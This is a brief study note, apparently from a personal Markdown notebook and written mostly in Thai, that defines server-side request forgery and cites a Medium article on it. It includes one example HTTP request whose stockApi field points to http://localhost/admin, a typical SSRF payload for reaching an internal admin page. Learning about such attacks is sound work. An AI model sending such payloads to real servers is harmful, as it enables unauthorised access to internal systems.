---
updated: 2024-10-27
tags:
  - security
---
2024-10-27

server-side requests forgery คือการส่ง request ที่จะยิงไปที่ internal ของ server

## Common SSRF attacks
```http
POST /product/stock HTTP/1.0 
Content-Type: application/x-www-form-urlencoded 
Content-Length: 118 
stockApi=http://localhost/admin
```

---
**Reference**
https://kixoqxq59.medium.com/ssrf-server-side-request-forgery-อธิบายการโจมตีและการป้องกัน-e80bf7198f07
